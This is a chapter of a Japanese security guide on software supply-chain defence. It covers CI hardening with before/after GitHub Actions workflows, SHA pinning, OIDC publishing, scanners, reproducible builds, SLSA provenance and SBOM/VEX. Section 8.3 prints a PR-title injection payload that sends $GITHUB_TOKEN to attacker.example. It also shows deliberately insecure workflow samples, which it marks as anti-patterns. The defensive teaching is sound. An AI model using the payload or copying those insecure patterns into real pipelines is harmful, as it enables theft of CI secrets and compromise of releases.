---
title: 第8章 ソフトウェアサプライチェーン防衛と再現可能ビルド
description: 依存関係・CI・配布経路のエンドツーエンド脅威モデル、40 桁 SHA 固定とスクリプトインジェクション防止、OIDC Trusted Publishing、依存更新クールダウン、Gitleaks/zizmor/OSV/cargo deny ゲート、再現可能ビルド、SLSA v1.1 Build L3 独立 Observer、CycloneDX SBOM/CBOM/VEX、耐量子リリース署名と検証手順を解説する。
lang: ja
author: Sorane Security Architecture Working Group
date: "2027-01-01"
status: published
---

# 第8章 ソフトウェアサプライチェーン防衛と再現可能ビルド

:::lead
第 II 部までで、アプリケーション本体を型安全・メモリ安全と強固なテストで固める方法を学びました。ところが現代の攻撃者は、堅牢なアプリ本体を正面から突破するより、**ビルド・依存パッケージ・CI/CD パイプラインという「裏口」を狙う**方がはるかに効率的であることを知っています。本章では、ソースコードから依存関係、CI 実行、成果物配布、導入側の検証までを一本の検証可能な鎖でつなぐサプライチェーン防衛を解説します。
:::

## 8.1 事故シナリオ：「アプリ本体は鉄壁だった」CLI がビルドパイプラインから乗っ取られるまで

ある開発チームが、第 5〜7 章のプラクティスを忠実に守り、Rust の `#![forbid(unsafe_code)]`・境界付きパーサ・[ファジング]{.index term="ファジング (Fuzzing)" sort="ふぁじんぐ"}まで備えた堅牢な公文書検証 CLI を開発しました。アプリケーションのコードレビューも丁寧で、既知の脆弱性もゼロです。

残るは自動リリースの整備だけでした。リリースタグを打ったら Linux / macOS 向けバイナリをビルドして公開する GitHub Actions ワークフローを、AI と公式サンプルを見ながら半日で組み上げます。どの設定も、世の中のオープンソースリポジトリで毎日のように見かける「普通の書き方」ばかりでした。サードパーティの Action は公式ドキュメントどおり `actions/checkout@v4` のようにメジャーバージョンタグで参照し、ワークフロー先頭の `permissions` は書き忘れて既定のまま（または「権限エラーが面倒だから」と `write-all`）にしました。フロントエンド同梱スクリプトの取得は `npm install`、パッケージ公開には以前取得した長期の `PUBLISH_TOKEN` をリポジトリシークレットへ保存します。さらに「バイナリさえ配布ページに置けばユーザーはすぐ使える」と考え、チェックサムや署名検証手順は後回しにしました。

数か月後、導入企業から「配布されたバイナリを実行すると、社内ネットワーク外の不審なドメインへ接続しようとする」という連絡が飛び込みます。調査の結果、チーム自身の Rust コードには 1 行も問題がありませんでした。侵入経路は 2 つ重なっていました。1 つは、参照していたサードパーティ製 GitHub Action の上流アカウントが侵害され、`@v4` という**可変タグ**が数時間だけ悪意あるコミットへ差し替えられたこと。もう 1 つは、ビルド中に動いた `postinstall` スクリプトが `write-all` 権限と長期公開トークンを奪い、公開パッケージ側へ直接すり替えたことです。しかも配布サイトにハッシュも来歴証明も署名もなかったため、**導入企業は「手元のバイナリが本物のコミットから作られたのか」を確かめる術すらありませんでした**。

この事故が突きつける教訓は重たいものです。ソフトウェアの信頼性は、**「私たちが書いたコードの品質」だけでは決まらない**のです。私たちが取り込んだ依存関係、それらを実行した CI ランナー、そして配布物を検証する仕組みまで含めて初めて、利用者へ安全なソフトウェアを届けられます。

## 8.2 依存関係・CI・配布経路のエンドツーエンド脅威モデル

サプライチェーン攻撃を整理するときは、「どこでコードやバイナリに異物が混入し得るか」を時系列の 4 段階で捉えます。

1. **上流の依存関係**: 悪意ある依存パッケージの混入です。人間や AI が存在しないパッケージ名をうっかり入力した隙を突く **[[term:typosquatting]]**（いわゆる「スロップスクワッティング」と呼ばれる、AI のハルシネーション由来の架空パッケージ名を攻撃者が先回り登録する手口も増えています）、社内専用パッケージと同名を公開レジストリへ登録する Dependency Confusion、そしてメンテナアカウント乗っ取り後に混入する `postinstall` や `build.rs` での任意コード実行が典型です。
2. **ソース管理と CI/CD パイプライン**: 開発者トークンやブランチ保護の不備による不正マージ、可変タグ（`@v4` / `@main`）の差し替え、PR タイトルやブランチ名に含まれるシェルメタ文字の注入（スクリプトインジェクション）、そしてビルドランナー上の長期シークレット窃取です。
3. **ビルド環境そのもの**: ビルドジョブが自分自身で「この成果物は正当です」と署名できる構造では、ビルド中に侵入した悪意ある依存スクリプトが署名鍵まで奪って偽の来歴証明を作ってしまいます。
4. **配布・更新経路**: 配布ミラーや CDN が侵害された際、利用者側にハッシュ照合・来歴検証・署名検証の仕組みがなければ、改ざん済みバイナリがそのまま本番環境へ導入されます。

```d2 alt="固定コミットとロック依存が静的監査とCIハードニングを通過し、Egress制限とOIDCを備えた隔離ランナーで再現可能ビルドを行い、ビルド境界外の独立SLSA L3 Observerがin-toto来歴を署名し、耐量子署名とSBOM/CBOM/VEXを同梱して配布され、利用者側が検証して導入可否を判定するエンドツーエンド信頼チェーン図" caption="図 8.1 SLSA v1.1 Build L3 と独立 Observer によるエンドツーエンド信頼チェーン"
direction: down

src: "1. ソース & 依存固定\nロック厳格一致・更新クールダウン\nAction 40桁 SHA 固定"
audit: "2. 決定的 CI ゲート\nGitleaks / zizmor / OSV / cargo deny\nIaC 検査・ライセンス境界監査"
build: "3. 隔離・再現可能ビルド\nEgress 制限・OIDC 短命認証\nSOURCE_DATE_EPOCH・SHA-384 生成"
obs: "4. 独立 SLSA L3 Observer\nビルド境界外で in-toto 来歴署名\n（ビルドジョブから署名鍵へ到達不能）" { shape: cylinder }
sign: "5. 配布パッケージング\n耐量子リリース署名\nSBOM / CBOM / VEX 同梱"
verify: "6. 利用者・配備側検証\nハッシュ・来歴・ピン留め公開鍵照合\n不一致なら導入をフェイルクローズ拒否"

src -> audit -> build -> obs -> sign -> verify
```

### なぜ「ビルドジョブ自身」ではなく独立 Observer が署名するのか

**[[term:slsa]] v1.1 Build Level 3** で最も重要な設計思想が、**「作る人（Build）」と「証明する人（Provenance Generator / Observer）」の信頼境界を分けること**です。もしビルドを実行するジョブがそのまま **[[term:in-toto]]** 来歴署名用の秘密鍵に触れるなら、依存パッケージの `build.rs` や `postinstall` に 1 行仕込まれるだけで「改ざんされたバイナリに対する正規の署名付き証明」が完成してしまいます。独立した再利用ワークフロー／Observer 側でビルド成果物のハッシュと実行コンテキストを観測して署名する構造にすれば、仮にビルドランナーが一時的に汚染されても署名鍵や来歴偽造まで到達させずに済みます。

## 8.3 CI/CD ハードニング実践（Before / After と 5 つの組織原則）

:::{note} 攻撃の仕組み: pull_request_target 注入と依存ハイジャック
GitHub Actions の通常の `pull_request` はフォーク元からの PR にシークレットを渡しませんが、`pull_request_target` はベースリポジトリ側の特権とシークレットを持ったまま動きます。そこに外部 PR のコードをチェックアウトして実行したり、PR タイトルをシェル変数へ直接展開したりすると、外部から本番デプロイ鍵を盗めます。また **タイポスクワッティング**や**再現不能ビルド**は、似た名前の偽パッケージやビルド途中の改ざんを通じて正規バイナリへ裏口を混ぜる手口であり、SHA 固定・[SLSA]{.index term="SLSA v1.1" sort="slsa"} 来歴・[再現可能ビルド]{.index term="再現可能ビルド" sort="さいげんかのうびるど"}で封じます。
:::

GitHub Actions を例に、ありがちな危険なリリースワークフローと堅牢化後のワークフローを順番に比較してみましょう（GitLab CI や Cloud Build など他の基盤でも、権限最小化・不変ダイジェスト固定・[[term:oidc]]・Egress 制限という原則は完全に同じです）。

### Before：公式サンプル寄せ集めで生まれがちな危険な YAML

```yaml title="bad/.github/workflows/release.yml"
name: Release
on:
  push:
    tags: ["v*"]
# NG: 既定または write-all の過剰権限
permissions: write-all

jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      # NG: 可変タグ参照（上流タグ差し替えで即座に任意コード実行）
      - uses: actions/checkout@v4
      # NG: ロック無視の再解決（ビルドごとに別バージョンが混入し得る）
      - run: npm install
      - run: cargo build --release
      # NG: 長寿命の静的トークンに依存（窃取されると永久に公開可能）
      - env:
          PUBLISH_TOKEN: ${{ secrets.LONG_LIVED_NPM_TOKEN }}
        run: npm publish
```

ここに加えて、PR 向けワークフローでよく踏まれる致命的な罠が **`pull_request_target` と式展開インジェクション**です。フォークからの PR タイトルやブランチ名をシェルへ直接展開してしまうと、リポジトリの書き込み権限やシークレットを丸ごと奪われます。

```yaml title="bad/.github/workflows/pr-comment.yml"
# NG: 危険: pull_request_target でフォーク PR 文字列を直接シェル展開
on: pull_request_target
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Reviewing PR: ${{ github.event.pull_request.title }}"
```

攻撃者が PR タイトルに `"; curl https://attacker.example?t=$GITHUB_TOKEN #` と書くだけで、`run:` スクリプトの構文そのものが書き換えられます。外部由来のコンテキスト値は必ず `env:` を経由して環境変数として渡し、シェル内では `"$PR_TITLE"` のように引用してデータと命令を分離します（第 5 章の原理そのものです）。

```yaml title="good/.github/workflows/pr-comment.yml"
# OK: 安全: 読取専用の pull_request イベント + env 経由でデータと命令を分離
on: pull_request
permissions:
  contents: read
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: printf 'Reviewing PR: %s\n' "$PR_TITLE"
```

### After：最小権限・40 桁 SHA 固定・ロックビルド・OIDC

```yaml title="good/.github/workflows/release.yml"
name: Release
on:
  push:
    tags: ["v*.*.*"]

# OK: トップレベルは常に最小（読取専用）に固定し、必要なジョブだけ個別に足す
permissions:
  contents: read

jobs:
  build_and_audit:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write # OIDC 短命トークンが必要なジョブのみ付与
    steps:
      # OK: 40 桁コミット SHA で完全固定（可読性のためコメントに版数を併記）
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false # 後続ステップへ GitHub トークンを残さない
      # OK: ロックファイル厳格一致で再解決と意図しない更新を防ぐ
      - run: npm ci
      - run: cargo build --locked --release
      - run: sha384sum dist/* > SHA384SUMS.txt
```

`persist-credentials: false` の 1 行は小さく見えますが、これを忘れると `checkout` が `.git/config` へ書き込んだ認証トークンを、後続のあらゆる依存ビルドスクリプトが読み取れてしまいます。なお「40 桁 SHA にすると更新が大変ではないか」という懸念には、Dependabot や Renovate の自動 PR 更新を組み合わせれば、可読性と更新効率を落とさずに不変固定を維持できます。

### 組織全体で効く 5 つの運用原則

1. **依存更新クールダウン（Release Age Gate）**: 新規公開されたばかりのパッケージ版を数時間以内に自動取り込みすると、侵害されたリリースがコミュニティに検知・取り下げされる前に踏み抜いてしまいます。**公開から 3〜7 日間ほど寝かせてから取り込むクールダウン期間**を Renovate 等に設定しつつ、重大 CVE やゼロデイの緊急修正時はレビューア承認と期限付き記録の下で即時適用できる**緊急バイパス経路**を必ず用意します。
2. **共通再利用ワークフローへの集約**: 数十個のリポジトリにそれぞれ YAML をコピペすると設定ドリフトが必ず起きます。検査ゲートは組織共通の再利用ワークフローにまとめ、各リポジトリからは 40 桁 SHA で参照します。
3. **CI ランナーの [[term:egress-control]]**: ビルド中に外部の未知ドメインへ秘密情報を送られないよう、レジストリや署名基盤など許可された FQDN のみに外向き通信を限定します。標準の GitHub-hosted ランナーはそのままでは Egress ファイアウォールを持たないため、SaaS CI では **StepSecurity Harden-Runner 等の Egress 監視・制御 Action（監査モード → 遮断モード）** から始め、Tier 1 のリリースビルドでは **VPC 内 Egress プロキシ配下の Self-hosted / 一時ランナー** を使う段階導入が現実的です。
4. **[[term:oidc]] Trusted Publishing**: 長期間の npm / PyPI / crates.io 公開トークンやクラウド鍵を CI シークレットへ置かず、実行時の短命 ID トークンで「このリポジトリのこのワークフローからの公開だけ」を許可します。
5. **本番データのテスト環境持ち込み禁止**: CI やステージング環境へ本番の個人情報・顧客文書を複製せず、合成データまたは不可逆匿名化データだけを使います。

## 8.4 決定的 CI スキャナと例外（Waiver）の統治

サプライチェーン防御を人手の目視に頼らず、**毎回同じ基準で落ちる自動検証ゲート**として組み込みます。

| 検証器（ツール例） | 自動検出するリスク | 運用上の急所 |
| --- | --- | --- |
| **Gitleaks** | コミット差分・履歴内の API キー、秘密鍵、トークン | PR ごと＋定期走査。検出時は削除だけでなく**鍵ローテーション**を必須化 |
| **zizmor** | ワークフローの SHA 未固定、過剰権限、`pull_request_target` 悪用、スクリプト注入 | AI が生成した YAML の抜け穴を数秒で赤くする |
| **OSV-Scanner / `cargo deny`** | 既知 CVE、未許可ライセンス、コア層への強コピーレフト（AGPL 等）混入 | ロックファイル一致と組にしてビルド前に遮断 |
| **IaC 静的検査** | Terraform / Dockerfile / K8s の公開バケット、過剰 IAM、暗号化無効 | 第 4 章の Policy-as-Code ゲートと直結 |
| **[[term:sbom]] / [[term:cbom]] 生成** | 未登録暗号、構成部品の把握漏れ、ドリフト | CycloneDX 1.6 形式で成果物と一緒に生成・署名 |

実務で必ずぶつかるのが、「上流ライブラリにまだ修正パッチが出ていない CVE で CI が赤くなり、緊急リリースまで止まってしまう」場面です。ここで「スキャナをいったん無効化する」のが最悪の選択です。代わりに第 1 章の **[[term:waiver]]** を機械可読台帳へ記録し、「(1) 対象 CVE/部品、(2) 当社製品で悪用不能な根拠または代替緩和策、(3) 承認者、(4) **必ず到達する失効期限**」の 4 点を揃えたときだけ一時通過させ、期限超過した瞬間に再び CI が赤くなる構造にしておきます。

```yaml title="security/waivers/CVE-2026-XXXXX.yaml"
id: WAIVER-2026-014
rule: cargo-audit/RUSTSEC-XXXX-YYYY
component: example-transitive-crate@0.4.2
reason: "上流パッチ未公開。当該 API は非信頼入力から到達不能（コールグラフ確認済）"
mitigation: "境界付きパーサ上限と Egress 既定拒否により悪用経路を遮断"
approver: "security-lead@example.com (Passkey HITL 承認済)"
expires_at: "2027-02-01" # 失効期限を超過すると CI が自動で再び赤くなる
```

ここで意識しておきたいのは、**[[term:cvss]] スコアが高い CVE が出たからといって一律に全リリースを止めると、自社コードから到達不能な脆弱性に工数を奪われ、本当に今狙われている脆弱性を見落とす**点です。実務では、[[term:vex]]（到達性の証明）に第 10 章で解説する **[[term:kev]]・[[term:epss]]・[[term:bod-26-04]]** のリスク基準を掛け合わせ、「即時ブロックして修正すべき脆弱性」と「緩和策と失効期限を付けた [[term:waiver]] で計画修正へ回す脆弱性」を機械的に切り分けます。

ライセンス境界も同様に、人間の目視ではなく `cargo deny` 等の決定的検証器で強制します。たとえば `MIT OR Apache-2.0` で配布するコアライブラリへ、AI がうっかり GPL / AGPL 依存や `unlicensed` クレートを持ち込んだとき、PR の段階で即座に遮断できれば法務リスクも公開直前の作り直しも防げます。

```toml title="deny.toml（ライセンス境界と脆弱性監査の最小例）"
[advisories]
version = 2
yanked = "deny"

[licenses]
version = 2
allow = ["MIT", "Apache-2.0", "BSD-3-Clause", "ISC", "Unicode-3.0"]
confidence-threshold = 0.8
```

## 8.5 再現可能ビルド、SLSA L3、SBOM/CBOM/VEX と耐量子リリース署名

ビルドを堅牢にしても、成果物を受け取る側（導入企業・顧客・自社の本番環境）が検証できなければ信頼の鎖は閉じません。

### 再現可能ビルド（Reproducible Builds）と現実的な割り切り

**[[term:reproducible-builds]]** とは、「同じソース・同じロック済み依存・同じビルド環境から、独立した誰がビルドしても**ビット単位でまったく同じバイナリ**（同一ハッシュ）が生成される」性質です。これを実現するには、タイムスタンプの埋め込みを `SOURCE_DATE_EPOCH` で固定し、ビルドディレクトリ絶対パスの埋め込みを除去（Rust なら `--remap-path-prefix` 等）し、ファイル並び順とツールチェーン版数を固定します。

もちろん、すべての巨大アプリケーションや GPU バイナリで初日から 100% の再現可能性を達成するのは容易ではありません。実務では **Tier 1 / Tier 2 の検証器・署名 CLI・Wasm モジュール**など「信頼の根幹にある小さなコア成果物」から再現可能ビルドを徹底し、独立した 2 環境で同じ SHA-384 ハッシュが出ることをリリース確認に組み込むのが現実的な落とし所です。

### SBOM・CBOM・VEX：成分表と「診断書」のセット配布

リリース成果物を公開するときは、バイナリ単体ではなく検証材料一式を同梱します。

- **[[term:sbom]]（CycloneDX 1.6 / SPDX）**: 製品に含まれる全ソフトウェア部品の機械可読な「成分表」。新しい CVE が公表されたとき、影響調査を数日ではなく数分で終わらせる土台になります。
- **[[term:cbom]]**: 使用する暗号アルゴリズム・鍵・プロトコルの台帳（第 6 章の 3 段階サンセットと連動）。
- **[[term:vex]]（OASIS CSAF 2.0）**: [SBOM]{.index term="SBOM" sort="sbom"} に既知 CVE を含む部品が載っていても、「当社の使い方ではその関数は呼ばれない／境界で遮断されており影響しない」ことを機械可読で表明する「診断書」です。[VEX]{.index term="VEX" sort="vex"} がないと、顧客のセキュリティ部門から「影響ゼロの CVE」に対する緊急確認メールが毎週殺到し、双方の運用が疲弊します。

さらに EU CRA（サイバーレジリエンス法）などの規制環境では、製品ライフサイクルを通じて SBOM・VEX・脆弱性報告窓口（`security.txt` 等）を維持する義務が現実のものとなっています。ビルド時に自動生成・署名する仕組みを最初から入れておけば、コンプライアンス対応は「四半期末の苦行」ではなく「毎回のリリースの副産物」になります。

```json title="release/vex-sample.json（OASIS CSAF / VEX の主張構造イメージ）"
{
  "document": {
    "category": "csaf_vex",
    "title": "example-cli VEX Statement",
    "publisher": { "name": "Example Corp" }
  },
  "vulnerabilities": [
    {
      "cve": "CVE-2026-99999",
      "product_status": { "known_not_affected": ["pkg:cargo/example-cli@2.0.0"] },
      "flags": [{ "label": "vulnerable_code_not_in_execute_path" }],
      "notes": [{ "category": "general", "text": "対象関数は CLI ビルド時の feature で無効化済" }]
    }
  ]
}
```

### 現場で踏みがちな SBOM / CBOM の 4 大アンチパターンと正しい運用

[[term:sbom]] や [[term:cbom]] は「とりあえずツールを回して JSON を吐き出せば完成」ではありません。実務でよく起きる 4 つの失敗パターンと正しい使い方は次のとおりです。

| アンチパターン | 現場で何が漏れる・壊れるか | 正しい運用パターン |
| --- | --- | --- |
| **ロックファイル／ソース宣言だけで SBOM を作る** | ベースコンテナ内の OS パッケージ（glibc / OpenSSL / curl）、C/C++ ソース丸コピー（Vendoring）、静的リンクライブラリが丸ごと抜ける | ロックファイル情報に加え、**最終ビルド成果物・コンテナイメージ自体を走査**（Syft / Trivy 等）して CI で合成し、成果物ハッシュと SLSA 来歴へ紐付ける |
| **ソースコード静的スキャンだけで CBOM を作る** | 動的リンクされた OpenSSL / BoringSSL、推移的ネイティブ依存、ALB/Nginx の TLS 設定、クラウド KMS / HSM 鍵が抜ける | 第 6 章 6.6 節の **3 層合成**（ソース／依存＋IaC・TLS・KMS 設定＋実行時観測）で台帳を構築する |
| **VEX なしの「生 SBOM 丸投げ」** | 到達不能・無効化済みの依存 CVE まで毎回アラート化し、開発も顧客も誤検知地獄で疲弊する | **[[term:vex]]**（到達性表明）と第 10 章の **[[term:kev]] / [[term:epss]] / [[term:bod-26-04]]** 基準をセットで運用する |
| **納品時に 1 回作って「棚晒し」にする（手動 Excel 管理）** | 依存更新や暗号設定変更の翌日から台帳が陳腐化し、緊急時にまったく役に立たない | リリース CI で毎回自動生成・差分監視（ドリフト検知）し、新 CVE 時の即時 Scoping（第 10 章）や暗号 3 段階サンセット（第 6 章）へ直結させる |

### SLSA L3 を初日から全部やろうとして挫折しないために

現場では「うちのチーム人数で独立 Observer や完全な再現可能ビルドまで初日から組めるだろうか」という現実的な悩みもよく聞かれます。答えは **「適合ティア（第 1 章）に沿って段階導入する」** ことです。まずは全リポジトリで 40 桁 SHA 固定・最小権限・ロックビルド・[Gitleaks]{.index term="Gitleaks" sort="gitleaks"} / [zizmor]{.index term="zizmor" sort="zizmor"} / OSV-Scanner を固め、次に **Tier 1 / Tier 2 の重要コンポーネント**（認証基盤・配布 CLI・コア Wasm）から [[term:oidc]] Trusted Publishing・[[term:slsa]] v1.1 Build L3 来歴・再現可能ビルド・耐量子署名へ引き上げます。基盤となる CI テンプレート（付録 C.2）を一度整えれば、2 つ目以降のリポジトリへの横展開コストは劇的に下がります。

### 利用者・導入側の検証コマンド

耐量子署名（ML-DSA-87 等）を検証する際の公開鍵は、配布ページ本文ではなく、独立した信頼チャネル（別ドメイン・事前合意・ハードウェア確認等）で事前にピン留めしておきます。

```sh title="利用者・導入事業者側の成果物検証コマンド例"
# 1. SHA-384 チェックサム検証（ダウンロード破損・単純差し替えの検出）
sha384sum -c SHA384SUMS.txt

# 2. SLSA Build Provenance と CycloneDX 1.6 SBOM/CBOM の検証
gh attestation verify app-cli-linux-x86_64.tar.gz \
  --repo example-org/app \
  --signer-workflow example-org/app/.github/workflows/release.yml
gh attestation verify app-cli-linux-x86_64.tar.gz \
  --repo example-org/app \
  --predicate-type https://cyclonedx.org/bom

# 3. 事前にピン留めした公開鍵による耐量子リリース署名検証
node scripts/release-pqc-sign.mjs verify \
  --in SHA384SUMS.txt \
  --sig SHA384SUMS.txt.pqc.sig.json \
  --pubkey-file "$TRUSTED_SIGNER_JWK"
```

### 閉域・分離環境（LGWAN・重要インフラ等）への承認済み持込ゲートとオフライン完結設計

自治体（LGWAN 接続系）や重要インフラ・金融・製造（OT）などの閉域・エアギャップ環境では、**「インターネット側のクラウド AI や開発環境で試作・ビルドし、成果物を閉域環境へ持ち込んで運用する」** ワークフローが現実的に発生します。ここで 2 つの設計上の急所を外すと、現場の運用とセキュリティが一気に破綻します。

1. **外部 CDN ゼロのオフライン完結設計**: AI が生成した HTML / JavaScript / Web アプリは、標準で Google Fonts・unpkg・jsDelivr・CDN 配信のアイコンやライブラリを `<script>` / `<link>` で参照しがちです。閉域網では外部通信が遮断されて画面が壊れるだけでなく、誤って外部接続が許可された環境でサプライチェーン侵害や情報漏えいの経路になります。閉域へ持ち込む成果物は、**フォント・JS・CSS・Wasm・依存パッケージをすべて単体バンドルまたは閉域内ミラーへ閉じ込め、外部 CDN 参照をゼロにする**（[[term:strict-csp]] の `default-src 'self'`・`connect-src 'none'` で機械検証する）のが鉄則です。
2. **無害化ゲートウェイ回避を防ぐ「承認済み持込ゲート」**: 既存の文書無害化ゲートウェイはコードやアーカイブの持ち込みを想定していないため、正規の持込手順が重すぎたり存在しなかったりすると、現場が**拡張子を `.txt` に改名して通す、Base64 テキストで貼り付ける、あるいは管理外の USB メモリを直挿しする**といった危険な回避行動（シャドー持込）に走ります。これを防ぐには、開発成果物専用の**承認済み持込ゲート**を設け、次の 4 段階を機械＋人手で通過したパッケージだけを閉域へ投入します。
   - **静的検査**: Gitleaks（秘密混入）・SAST / Lint・外部 CDN / 危険 API 参照の有無・ライセンス監査を自動実行する。
   - **人手レビュー**: 作成者以外の担当者（[[term:hitl]]）が差分・権限・外部通信先・依存追加の妥当性を確認する。
   - **ハッシュ・来歴照合**: インターネット側で生成した SHA-384 チェックサム（および可能な場合は [[term:slsa]] 来歴・署名）を閉域側へ受け渡す直前・直後に照合し、移送中の改ざんを封じる。
   - **オフライン [[term:sbom]] 突合**: 成果物に同梱した CycloneDX SBOM を、閉域内へ定期同期したオフライン脆弱性 DB（OSV / KEV スナップショット等）と突合し、重大 CVE を含む依存の持ち込みを遮断する。

## 8.6 事業者向け設計レビュー・受入チェックリスト

- [ ] 全サードパーティ Action / 再利用ワークフローが **40 桁コミット SHA で固定**され、トップレベル権限が `contents: read` に絞られ、`persist-credentials: false` と式展開インジェクション対策（`env:` 経由）が徹底されているか。
- [ ] 対応するレジストリ・クラウドで長期公開シークレットを廃して **[[term:oidc]] Trusted Publishing** を採用し、CI ランナー **[[term:egress-control]]**（監査 → 遮断、または Tier 1 隔離ランナー）と依存更新クールダウン期間（緊急 CVE バイパス経路込み）が導入されているか。
- [ ] `cargo build --locked` / `npm ci` に加え、**Gitleaks / zizmor / OSV-Scanner（`cargo deny`）/ IaC 検査**が PR 必須ゲートになっており、例外（[[term:waiver]]）に必ず失効期限があるか。
- [ ] 全リポジトリで SHA 固定・実態ベースの **[[term:sbom]]**（ロックファイルだけでなく最終成果物／コンテナイメージ走査を含む）・署名付き来歴（SLSA L1〜L2）を基礎とし、**Tier 1 配布物**（CLI / SDK / 共通基盤イメージ・コア Wasm 等）で **[[term:reproducible-builds]]** と **独立 Observer による [[term:slsa]] v1.1 Build L3 来歴（[[term:in-toto]]）**、[[term:cbom]] / **[[term:vex]]** セット運用および耐量子署名の検証手順が提供されているか（棚晒し運用をせず毎リリース自動生成）。
- [ ] 閉域・分離環境（LGWAN 等）へ持ち込む成果物がある場合、**外部 CDN ゼロのオフライン完結設計**と**承認済み持込ゲート**（静的検査＋人手レビュー＋ハッシュ照合＋オフライン SBOM 突合）が運用され、CI・ステージング環境にも本番の個人情報・機密データが持ち込まれていないか。

:::{tip} 設計演習 8.1：CI パイプラインの「単一信頼点」を洗い出す
自組織で最も重要なリポジトリのリリースワークフローを開き、次の 4 つを点検してください。(1) 可変タグ（`@v4` や `@main`）で参照されている外部 Action や未ピン留めイメージは何個ありますか？ (2) `pull_request_target` や `${{ github.event... }}` の直接シェル展開というスクリプト注入経路はありませんか？ (3) もし依存パッケージの `build.rs` や `postinstall` に悪意あるコードが紛れ込んだ場合、リリース署名鍵や本番デプロイ権限へ到達できてしまいますか？ (4) 昨日リリースされた成果物が、どのコミット・どのワークフローから作られたかを**暗号学的に検証**するコマンドを手順書に書けますか？
:::

## 8.7 参考文献・関連標準

- SLSA（Supply-chain Levels for Software Artifacts）v1.1 Specification
- [in-toto]{.index term="in-toto Provenance" sort="in-toto"} Attestation Framework
- Reproducible Builds（`SOURCE_DATE_EPOCH` / 再現可能ビルド指針）
- CycloneDX 1.6（SBOM / [CBOM]{.index term="CBOM (CycloneDX 1.6)" sort="cbom"}）・OASIS CSAF 2.0（VEX）
- GitHub Actions Security Hardening Guide / `zizmor` / OSV-Scanner / `cargo deny`
